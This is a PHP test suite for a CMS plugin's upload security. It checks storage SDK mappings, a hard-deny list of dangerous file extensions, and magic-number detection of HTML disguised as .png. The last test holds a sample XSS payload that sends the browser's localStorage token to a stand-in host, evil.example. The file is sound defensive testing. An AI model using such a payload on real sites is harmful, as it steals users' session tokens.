<?php

declare(strict_types=1);

use plugin\cccms\support\storage\StorageDriver;
use plugin\cccms\support\storage\StorageManager;

return static function (): void {
    suite('上传安全（P0-2 存储型 XSS 防线）');

    test('云存储 SDK 映射：本地无依赖，三个云驱动各指向自己的包', function (): void {
        same(null, StorageManager::sdk('local'), '本地存储不需要任何 SDK');
        same(null, StorageManager::sdk('unknown'), '未知驱动不指向任何包');

        $expect = [
            'oss'   => 'aliyuncs/oss-sdk-php',
            'cos'   => 'qcloud/cos-sdk-v5',
            'qiniu' => 'qiniu/php-sdk',
        ];
        foreach ($expect as $driver => $package) {
            $sdk = StorageManager::sdk($driver);
            ok($sdk !== null, "{$driver} 应有 SDK 映射");
            same($package, $sdk['package'], "{$driver} 的 composer 包名");
            ok($sdk['class'] !== '', "{$driver} 的 SDK 入口类");
        }
    });

    test('危险扩展名在硬拒绝名单中（不受后台白名单影响）', function (): void {
        foreach (['svg', 'svgz', 'html', 'htm', 'xhtml', 'shtml', 'xml', 'xsl', 'mhtml'] as $ext) {
            ok(
                in_array($ext, StorageDriver::DANGEROUS_EXT, true),
                "{$ext} 应被 DANGEROUS_EXT 硬拒绝"
            );
        }
        // 正常的图片扩展名不允许进入危险名单（防止误伤）
        ok(!in_array('png', StorageDriver::DANGEROUS_EXT, true), 'png 不应被误判为危险类型');
    });

    test('把 HTML 脚本改名为 .png，魔数识别仍是 text/html（证明校验前提成立）', function (): void {
        if (!class_exists(\finfo::class)) {
            Suite::$skipped++;
            echo '  ' . Suite::color('○ 跳过', 'gray') . " 魔数校验（缺少 finfo 扩展）\n";
            return;
        }

        $tmp = tempnam(sys_get_temp_dir(), 'cccms-magic-');
        file_put_contents($tmp, "<html><script>fetch('https://evil.example/?c='+localStorage.getItem('token'))</script></html>");
        $mime = (string)(new \finfo(FILEINFO_MIME_TYPE))->file($tmp);
        unlink($tmp);

        same('text/html', $mime, 'HTML 内容即使命名为 .png，finfo 也应识别为 text/html');
    });
};
